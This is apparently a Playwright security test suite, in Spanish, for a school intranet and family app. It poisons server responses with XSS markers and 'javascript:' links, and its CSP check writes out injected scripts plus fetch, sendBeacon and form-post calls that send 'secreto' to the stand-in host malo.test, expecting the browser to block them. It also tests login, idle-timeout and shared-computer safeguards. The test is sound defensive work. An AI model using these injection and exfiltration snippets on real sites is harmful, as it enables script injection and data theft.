// Ataques en el navegador, con un colegio inventado y sin salir de este computador. Dos partes:
// 1) Código malicioso en los textos: todo lo que llega del servidor viene con una trampa pegada en cada palabra (nombres, cursos,
//    notas, noticias, avisos, enlaces…), y un robot toca todos los botones de la intranet, la administración y la app. Si alguna
//    pantalla no protegiera un texto, la trampa se convertiría en parte de la página. Lo que se agregue después queda probado solo.
//    Cada vez toca en otro orden; si algo falla, SEMILLA=<el número que muestra> repite el mismo recorrido.
// 2) Los candados: el código en un equipo nuevo, el computador compartido, el cierre a los 30 minutos sin uso, la contraseña que
//    pide la administración una vez al día.                                                   node pruebas/ui-seguridad.test.mjs
import { createRequire } from "node:module";
const { chromium } = createRequire(import.meta.url)("playwright");
import { api, entrar, env, w, sq, estado, rutDe, NOMBRES, APELLIDOS, prueba, resumen, ORIGEN, pasarCodigo } from "./arnes.mjs";
import { recienEstrenado } from "./legible.mjs";

const C7 = "7° básico A", C8 = "8° básico A", LEN = "Lenguaje y Comunicación", MAT = "Matemática", DIR = "direccion@colegio-ejemplo.test", JEFA = "jefa7@colegio-ejemplo.test";
const enDias = (n) => new Date(Date.now() + n * 864e5).toISOString().slice(0, 10);

// ---------- Un colegio inventado, con algo escrito en cada parte ----------
const adm = await entrar(DIR, "Rio.Verde.2026"), hecho = [];
const mandar = async (que, ruta, d) => { const [s, j] = await api(ruta, d); if (s !== 200) hecho.push(`${que}: ${s} ${JSON.stringify(j).slice(0, 160)}`); return j; };
const { modulos } = (await api("/config"))[1];
const COLEGIO = { nombre: "Colegio Ejemplo", cursos: [{ nombre: C7, asignaturas: [LEN, MAT] }, { nombre: C8, asignaturas: [LEN, MAT] }], encargado: "Inspectoría General", avisar: ["inspectoria@colegio-ejemplo.test"],
  modulos: { ...Object.fromEntries(Object.keys(modulos).map((k) => [k, true])), corrigeya: false } };
await mandar("colegio", "/colegio/guardar", { sesion: adm, colegio: COLEGIO });
await mandar("estudiantes", "/colegio/estudiantes/importar", { sesion: adm, guardar: true, filas: NOMBRES.slice(0, 12).map((n, i) => { const [a, b] = APELLIDOS[i % 10].split(" "); return { rut: rutDe(25000000 + i), nombre: `${a} ${b}, ${n}`, curso: i < 7 ? C7 : C8, imagen: true }; }) });
await mandar("profesores", "/colegio/profesores/importar", { sesion: adm, guardar: true, profesores: [{ correo: JEFA, nombre: "Carmen Jefa Prueba", cursos: [C7, C8], asignaturas: { [C7]: [LEN, MAT], [C8]: [LEN] } }, { correo: "mate@colegio-ejemplo.test", nombre: "Jorge Matemática Prueba", cursos: [C7], asignaturas: { [C7]: [MAT] } }] });
await mandar("jefatura", "/colegio/jefe", { sesion: adm, curso: C7, correo: JEFA });
const jefa = await entrar(JEFA), ids = (await mandar("curso", "/curso/intranet/curso", { sesion: jefa, curso: C7 })).estudiantes.map((e) => e.id);
for (const [i, titulo] of ["Prueba de fracciones", "Trabajo de lectura"].entries()) await mandar("notas", "/curso/evaluaciones/guardar", { sesion: jefa, curso: C7, asignatura: i ? LEN : MAT, tipo: "Prueba", titulo, fecha: enDias(-9 - i), notas: Object.fromEntries(ids.map((id, k) => [id, (3 + k * 0.5).toFixed(1)])) });
await mandar("apoyo", "/curso/intranet/apoyo", { sesion: jefa, curso: C7, id: ids[1], tipos: ["PIE"], medidas: ["Más tiempo en las evaluaciones"], clases: "Sentarse adelante siempre", pruebas: "Letra grande y clara" });
await mandar("entrevista", "/curso/entrevistas/guardar", { sesion: jefa, entrevista: { curso: C7, est: ids[0], fecha: enDias(-3), con: "apoderado", asistentes: "Mamá y papá", motivo: "Bienestar socioemocional", temas: "Conversamos del segundo semestre", acuerdos: [{ texto: "Llamar en dos semanas", fecha: enDias(9) }] } });
for (const [titulo, tipo] of [["Prueba de Matemática", "prueba"], ["Salida al museo", "salida"]]) await mandar("agenda", "/curso/fecha", { sesion: jefa, fecha: { curso: C7, fecha: enDias(3), hora: "a las 08:30", titulo, tipo, asignatura: MAT, descripcion: "Traer lápiz y goma" } });
const falta = (await mandar("reglamento", "/curso/anotaciones", { sesion: jefa, curso: C7 })).faltas[0];
await mandar("anotación", "/curso/anotaciones/guardar", { sesion: jefa, curso: C7, id: ids[2], codigo: falta.c, asignatura: LEN, nota: "Conversó durante la clase" });
await mandar("aviso", "/direccion/aviso", { sesion: adm, aviso: { titulo: "Reunión de apoderados", texto: "El jueves a las 19:00", nivel: "importante", cursos: [], notificar: false, firma: "La Dirección" } });
await mandar("material", "/curso/materiales/guardar", { sesion: jefa, titulo: "Video de fracciones", tipo: "video", asignatura: MAT, cursos: [C7], descripcion: "Míralo antes de la prueba", enlace: "https://www.youtube.com/watch?v=abcdefghijk" });
const noti = await mandar("noticia", "/curso/noticias/guardar", { sesion: adm, diseno: "titular", datos: { etiqueta: "Talleres de invierno", titulo: "Parte el taller de ajedrez", bajada: "Los lunes en la biblioteca" }, texto: "Se inscriben en la oficina", cursos: [], personas: {}, fotos: [] });
if (noti.id) { const { t } = await mandar("enviar noticia", "/curso/noticias/enviar", { sesion: adm, id: noti.id, t: noti.t }); await mandar("publicar noticia", "/curso/noticias/publicar", { sesion: adm, id: noti.id, t, app: true, web: true }); }
const entraFamilia = async () => { const f = (await mandar("códigos", "/colegio/app/codigos", { sesion: adm, curso: C7 })).estudiantes[0]; return mandar("familia", "/familia/entrar", { rut: f.rut, codigo: f.apo.codigo }); };
await entraFamilia();
prueba("el colegio de prueba quedó con algo en cada parte", !hecho.length, hecho);

// ---------- La trampa ----------
const MALO = `'"></textarea></title></select><b/data-xss>x</b>`;
const LIBRES = new Set(["nombre", "corto", "titulo", "texto", "descripcion", "autor", "firma", "nota", "temas", "hora", "logo", "color", "etiqueta", "bajada", "detalle", "asistentes", "de", "jefe", "encargado", "error"]);
const trampa = (v) => v.split(" ").map((x) => x + MALO).join(" ");
const esTexto = (k, v) => v && v.length < 5000 && (/[\s@°áéíóúñ]/i.test(v) || LIBRES.has(k));
const envenenar = (x, k = "") => typeof x === "string" ? (/^https:\/\//.test(x) ? "javascript:window.__malo=1//" + x : esTexto(k, x) ? trampa(x) : x)
  : Array.isArray(x) ? x.map((y) => envenenar(y, k)) : x && typeof x === "object" ? Object.fromEntries(Object.entries(x).map(([a, b]) => [/[\s°áéíóúñ]/i.test(a) ? trampa(a) : a, a === "sesion" ? b : envenenar(b, a)])) : x;
const limpiar = (t) => t.replaceAll(JSON.stringify(MALO).slice(1, -1), "").replaceAll("javascript:window.__malo=1//", "");

const navegador = await chromium.launch(), afuera = [];
let pendientes = 0;
const SEMILLA = Number(process.env.SEMILLA) || 1 + Math.floor(Math.random() * 1e6);
let paso = SEMILLA; const azar = () => (paso = (paso * 48271) % 2147483647) / 2147483647;
async function abrir({ veneno = false, guardado = {}, ...o } = {}) {
  const ctx = await navegador.newContext({ viewport: { width: 1280, height: 900 }, serviceWorkers: "block", locale: "es-CL", timezoneId: "America/Santiago", ...o });
  await recienEstrenado(ctx);
  await ctx.addInitScript((g) => { for (const [k, v] of Object.entries(g)) if (!localStorage.getItem(k)) localStorage.setItem(k, v); window.print = () => {}; window.open = () => null; }, guardado);
  await ctx.route("**/*", async (ruta) => {
    const req = ruta.request(), u = req.url();
    if (!u.startsWith(ORIGEN)) { afuera.push(u); return ruta.abort(); }
    pendientes++;
    try {
      const post = req.method() === "POST";
      const r = await w.fetch(new Request(u, { method: req.method(), headers: { ...req.headers(), "cf-connecting-ip": "10.1.2.3", ...(post ? { origin: ORIGEN } : {}) }, body: post ? (veneno ? limpiar(req.postData() || "") : req.postData()) : undefined }), env);
      const h = Object.fromEntries(r.headers); let b = Buffer.from(await r.arrayBuffer());
      if (veneno && /^application\/json/.test(h["content-type"] || "")) b = Buffer.from(JSON.stringify(envenenar(JSON.parse(b.toString("utf8")))));
      await ruta.fulfill({ status: r.status, headers: h, body: b });
    } catch (e) { await ruta.abort().catch(() => null); } finally { pendientes--; }
  });
  const p = await ctx.newPage(); p.setDefaultTimeout(8000);
  p.on("dialog", (d) => d.accept().catch(() => null)); // («¿Salir sin guardar?»: sí)
  return { ctx, p };
}
const quieto = async (p) => { await p.waitForTimeout(15); for (let i = 0; i < 60 && pendientes; i++) await p.waitForTimeout(15); };
// Lo que no debe existir nunca: la trampa como parte de la página, un enlace con código o el código corriendo
const cayo = (p) => p.evaluate(() => {
  const e = document.querySelector("[data-xss]"), l = document.querySelector('[href^="javascript:" i], [src^="javascript:" i], [action^="javascript:" i]');
  return window.__malo ? "corrió código" : e ? "trampa: " + ((e.previousElementSibling || e.parentElement || e).outerHTML || "").slice(0, 260) : l ? "enlace: " + l.outerHTML.slice(0, 200) : "";
});
// El robot: escribe la trampa en los campos vacíos y toca, cada vez, el botón que menos ha tocado
async function recorrer(nombre, p, direcciones, pasos) {
  const malos = new Set(), textos = new Set(); let conTrampa = 0;
  const revisar = async (donde) => { const x = await cayo(p); if (x) malos.add(`${donde}: ${x}`); if (await p.evaluate(() => document.body.innerText.includes("<b/data-xss>"))) conTrampa++; };
  for (const d of direcciones) {
    await p.goto(ORIGEN + d.replaceAll("MALO", encodeURIComponent(MALO)).replaceAll("CURSO", encodeURIComponent(trampa(C7)))); await quieto(p); await revisar(d);
    if (/MALO/.test(d)) continue;
    for (let i = 0; i < pasos; i++) {
      const toco = await p.evaluate(([malo, suerte]) => {
        const v = (window.__tocados = window.__tocados || JSON.parse(sessionStorage.getItem("tocados") || "{}")), visible = (e) => e.getClientRects().length && !e.disabled && !e.closest("[hidden]");
        for (const c of document.querySelectorAll('input[type="text"], input[type="search"], input:not([type]), textarea')) if (visible(c) && !c.value && !c.readOnly) { c.value = "Texto" + malo; c.dispatchEvent(new Event("input", { bubbles: true })); }
        const firma = (e) => [e.tagName, e.dataset.a || e.id || e.getAttribute("href") || "", e.dataset.v || "", (e.textContent || "").replace(/'"><\/textarea>.*?<\/b>/g, "").trim().slice(0, 14)].join("|");
        const l = [...document.querySelectorAll('button, [data-a], a[href^="#"], summary, select')].filter((e) => visible(e) && !/salir|cerrar-ses|sacar|borrar|quitar|eliminar|descargar|imprimir|otra-cuenta|cambiar-cuenta/i.test(e.dataset.a || e.id || "") && !/cerrar sesi/i.test(e.textContent || ""));
        if (!l.length) return "";
        const e = l.map((x, k) => [v[firma(x)] || 0, ((k + 1) * suerte * 7919) % 1, x]).sort((a, b) => a[0] - b[0] || a[1] - b[1])[0][2], f = firma(e);
        v[f] = (v[f] || 0) + 1; try { sessionStorage.setItem("tocados", JSON.stringify(v)); } catch (x) { /* nada */ }
        if (e.tagName === "SELECT") { e.selectedIndex = (e.selectedIndex + 1) % Math.max(1, e.options.length); e.dispatchEvent(new Event("change", { bubbles: true })); } else e.click();
        return f;
      }, [MALO, azar()]).catch(() => "?");
      if (!toco) break;
      textos.add(toco); await quieto(p); await revisar(d + " · " + toco);
    }
  }
  if (process.env.VER) console.log([...textos].join("  "));
  prueba(`${nombre}: ${textos.size} botones distintos y ninguna trampa se activa`, !malos.size && textos.size > 8 && conTrampa > 5, { semilla: SEMILLA, malos: [...malos].slice(0, 4), botones: textos.size, conTrampa });
}

console.log("Código malicioso en todos los textos");
const visitas = [
  ["la intranet de quien hace clases", { guardado: { "idoc-intranet": jefa } }, ["/intranet/", "/intranet/#c=CURSO&p=notas", "/intranet/#c=CURSO&p=apoyos", "/intranet/#c=CURSO&p=sala", "/intranet/#c=CURSO&p=observaciones", "/intranet/#v=agenda", "/intranet/#v=anotaciones", "/intranet/#v=entrevistas", "/intranet/#v=materiales", "/intranet/#v=noticias", "/intranet/#v=planificaciones", "/intranet/#v=informes", "/intranet/#v=jefatura", "/intranet/#v=perfil",
    "/intranet/#v=MALO&k=MALO&e=MALO", "/intranet/#c=MALO&p=MALO"], 24],
  ["la intranet de la dirección", { guardado: { "idoc-intranet": adm } }, ["/intranet/", "/intranet/#c=CURSO&p=notas", "/intranet/#v=noticias", "/intranet/#v=materiales", "/intranet/#v=alertas"], 24],
  ["la administración", { guardado: { "idoc-intranet": adm } }, ["/admin/", "/admin/#colegio", "/admin/#cursos", "/admin/#estudiantes", "/admin/#profesores", "/admin/#app", "/admin/#materiales", "/admin/#noticias", "/admin/#reglamento", "/admin/#registro", "/admin/#respaldo", "/admin/#MALO"], 14],
  ["la app de las familias", async () => { const f = await entraFamilia(); return { guardado: { "idoc-app-estudiantes": JSON.stringify([{ sesion: f.sesion, id: f.id, nombre: f.nombre, curso: f.curso }]), "idoc-app-modo": "familia" }, viewport: { width: 390, height: 844 } }; }, ["/app/", "/app/#MALO"], 40],
  ["la app del equipo del colegio", { guardado: { "idoc-app-equipo": adm, "idoc-app-modo": "equipo" }, viewport: { width: 390, height: 844 } }, ["/app/"], 40],
];
for (const [nombre, o, direcciones, pasos] of visitas) {
  // El robot toca de todo en la administración (apaga partes, cambia el código de una familia): cada visita parte con el colegio como estaba
  await mandar("colegio", "/colegio/guardar", { sesion: adm, colegio: COLEGIO });
  const { ctx, p } = await abrir({ veneno: true, ...(typeof o === "function" ? await o() : o) }); await recorrer(nombre, p, direcciones, pasos); await ctx.close();
}

let { ctx, p } = await abrir({ veneno: true });
const enlaces = []; for (const d of ["/", "/?MALO", "/#MALO", "/intranet/", "/intranet/#primeravez=MALO", "/intranet/?panel=MALO", "/intranet/?MALO=MALO", "/admin/?MALO", "/app/?MALO", "/app/#MALO", "/noticias/MALO", "/noticias/?MALO", "/MALO", "/archivo/MALO"]) { await p.goto(ORIGEN + d.replaceAll("MALO", encodeURIComponent(MALO))); await quieto(p); await p.waitForTimeout(60); const x = await cayo(p); if (x) enlaces.push(`${d}: ${x}`); }
prueba("un enlace preparado por alguien de afuera no mete código en la página", !enlaces.length, enlaces);
// Lo mismo guardado de verdad en la base: la página pública la arma el servidor (el robot pudo apagarla o retirar la noticia)
await mandar("colegio", "/colegio/guardar", { sesion: adm, colegio: COLEGIO });
sq.prepare("UPDATE noticias SET estado = 'publicada', en_web = 1, publicada = ?, titulo = ?, datos = ?, texto = ?, autor_nombre = ?").run(Date.now(), "T" + MALO, JSON.stringify({ etiqueta: "E" + MALO, titulo: "T" + MALO, bajada: "B" + MALO }), "X" + MALO + "<script>window.__malo=1</script>", "A" + MALO);
const publica = []; for (const d of ["/noticias/", "/noticias/" + noti.id]) { await p.goto(ORIGEN + d); await quieto(p); publica.push((await cayo(p)) || ((await p.evaluate(() => document.documentElement.innerHTML.includes("data-xss"))) ? "" : "no se ve la noticia")); }
prueba("la página pública de noticias tampoco", !publica.join(""), publica);

console.log("Y si algún día se colara código, el navegador lo frena");
for (const [ruta, sel] of [["/intranet/", "#inCorreo"], ["/app/", "body"], ["/admin/", "body"], ["/", "body"], ["/noticias/", "body"]]) {
  await p.goto(ORIGEN + ruta); await p.waitForSelector(sel); afuera.length = 0;
  const r = await p.evaluate(async () => {
    document.body.insertAdjacentHTML("beforeend", '<img src="x" onerror="window.__malo=1"><iframe srcdoc="<script>parent.__malo=1</script>"></iframe><form id="xf" action="https://malo.test/robar" method="post"><input name="d" value="secreto"></form>');
    const s = document.createElement("script"); s.textContent = "window.__malo=1"; document.body.append(s);
    const s2 = document.createElement("script"); s2.src = "https://malo.test/x.js"; document.body.append(s2);
    new Image().src = "https://malo.test/?d=secreto"; document.getElementById("xf").submit();
    const f = await fetch("https://malo.test/?d=secreto").then(() => "salió", () => "frenado"); try { navigator.sendBeacon("https://malo.test/", "secreto"); } catch (e) { /* frenado */ }
    await new Promise((ok) => setTimeout(ok, 150)); return [f, window.__malo || 0];
  });
  prueba(`${ruta}: no corre código ajeno ni manda datos afuera`, r[0] === "frenado" && !r[1] && !afuera.length, [r, afuera]);
}
await ctx.close();

// ---------- Los candados ----------
const dentro = "#inMenu .in-menu__grupo", quitarTopes = () => sq.exec("DELETE FROM envios_codigo; DELETE FROM intentos; DELETE FROM codigos");
const ingresar = async (q, correo, clave, compartido) => { await q.goto(ORIGEN + "/intranet/"); await q.waitForSelector("#inCorreo"); await q.fill("#inCorreo", correo); await q.fill("#inClave", clave); if (compartido) await q.check("#inCompartido"); await q.click("#inEntrar button[type=submit]"); return pasarCodigo(q); };
const guardadoEn = (q) => q.evaluate(() => [{ ...localStorage }, { ...sessionStorage }].map((x) => JSON.stringify(x)));
quitarTopes();
console.log("El código en un equipo nuevo");
({ ctx, p } = await abrir());
prueba("la dirección, en un equipo nuevo, además escribe el código del correo", await ingresar(p, DIR, "Rio.Verde.2026"));
await p.evaluate(() => { localStorage.removeItem("idoc-intranet"); });
prueba("en ese mismo equipo no lo vuelve a pedir", !(await ingresar(p, DIR, "Rio.Verde.2026")));
await ctx.close(); ({ ctx, p } = await abrir());
prueba("en otro equipo, sí", await ingresar(p, DIR, "Rio.Verde.2026"));

console.log("La administración pide la contraseña una vez al día");
await p.goto(ORIGEN + "/admin/#profesores"); await p.waitForFunction(() => /colegio-ejemplo\.test/.test(document.body.innerText));
const real = Date.now, mover = (h) => { Date.now = () => real() + h * 3600e3; };
mover(13); await p.reload(); await p.waitForSelector("dialog.ad-clave");
prueba("al otro día no muestra nada sin la contraseña", !/colegio-ejemplo\.test/.test(await p.evaluate(() => document.body.innerText)));
await p.fill("dialog.ad-clave input", "equivocada"); await p.click("dialog.ad-clave button[type=submit]"); await p.waitForFunction(() => /no es tu contraseña/.test(document.querySelector("dialog.ad-clave [role=alert]").textContent));
await p.fill("dialog.ad-clave input", "Rio.Verde.2026"); await p.click("dialog.ad-clave button[type=submit]"); await p.waitForSelector("dialog.ad-clave", { state: "detached" });
await p.waitForFunction(() => /colegio-ejemplo\.test/.test(document.body.innerText));
prueba("con la contraseña, sigue donde estaba", /#profesores/.test(p.url()));
Date.now = real; quitarTopes(); await ctx.close();

console.log("Un computador que usan varias personas");
({ ctx, p } = await abrir());
await p.clock.install();
await ingresar(p, JEFA, "Prueba.2026x", true);
let [enEquipo, enPestana] = await guardadoEn(p);
prueba("la sesión no queda en el equipo, solo en la pestaña", !/idoc-intranet":/.test(enEquipo) && /idoc-intranet-corta/.test(enPestana), enEquipo);
await p.goto(ORIGEN + "/intranet/#v=agenda"); await p.waitForSelector("[data-a=ag-nueva], #inAgForm");
if (!(await p.$("#inAgForm"))) await p.click("[data-a=ag-nueva]");
await p.waitForSelector("#inAgForm"); await p.fill('#inAgForm [name="titulo"]', "Lo que estaba escribiendo"); await p.clock.runFor(1000);
[enEquipo, enPestana] = await guardadoEn(p);
prueba("lo que se escribe tampoco queda en el equipo", !/estaba escribiendo/.test(enEquipo) && /estaba escribiendo/.test(enPestana), [enEquipo.slice(0, 200), enPestana.slice(0, 200)]);
await p.clock.runFor(25 * 60e3); await p.mouse.click(5, 5); await p.clock.runFor(25 * 60e3);
prueba("mientras se usa, no se cierra", !!(await p.$("#inAgForm")));
await p.clock.runFor(6 * 60e3); await p.waitForSelector("#inCorreo");
prueba("a los 30 minutos sin uso se cierra, avisa y guarda lo escrito", /30 minutos/.test(await p.evaluate(() => document.body.innerText)) && /Recuperar/.test(await p.evaluate(() => document.body.innerText)) && !(await p.evaluate(() => sessionStorage.getItem("idoc-intranet-corta"))));
await p.fill("#inCorreo", JEFA); await p.fill("#inClave", "Prueba.2026x"); await p.click("#inEntrar button[type=submit]"); await p.waitForSelector(dentro, { state: "attached" });
await p.goto(ORIGEN + "/intranet/"); await p.waitForFunction(() => /sin guardar/.test(document.body.innerText));
prueba("al volver a entrar, lo recupera", /Lo que estaba escribiendo/.test(await p.evaluate(() => document.body.innerText)));
// Cerrar la pestaña y volver a abrirla a la hora (Chrome la repone con lo que tenía): ya no sirve
await p.evaluate(() => sessionStorage.setItem("idoc-intranet-uso", String(Date.now() - 3600e3))); await p.reload(); await p.waitForSelector("#inCorreo");
prueba("una pestaña repuesta después de una hora no abre la sesión", !(await p.evaluate(() => sessionStorage.getItem("idoc-intranet-corta"))));
await ctx.close();

console.log("La administración en un computador compartido");
({ ctx, p } = await abrir());
await p.clock.install(); await ingresar(p, DIR, "Rio.Verde.2026", true);
await p.goto(ORIGEN + "/admin/#estudiantes"); await p.waitForSelector("#adEstVer"); await p.selectOption("#adEstVer", { index: 1 }); await p.waitForFunction(() => /25\.?000\.?00/.test(document.body.innerText));
await p.clock.runFor(31 * 60e3); await p.waitForFunction(() => /Entra primero/.test(document.body.innerText));
prueba("a los 30 minutos sin uso no quedan los RUT en la pantalla", !/25\.?000\.?00/.test(await p.evaluate(() => document.documentElement.innerHTML)));
await ctx.close();

console.log("Cerrar sesión");
({ ctx, p } = await abrir());
await ingresar(p, JEFA, "Prueba.2026x");
await p.evaluate((s) => localStorage.setItem("idoc-app-equipo", s), jefa);
await p.evaluate(() => document.querySelector("[data-m=salir]").click()); await p.waitForSelector("#inCorreo");
[enEquipo, enPestana] = await guardadoEn(p);
prueba("no deja ninguna sesión en el equipo (tampoco la de la app)", !/"idoc-intranet"|idoc-app-equipo|idoc-intranet-corta/.test(enEquipo + enPestana), enEquipo);
await ctx.close();

await navegador.close();
resumen();
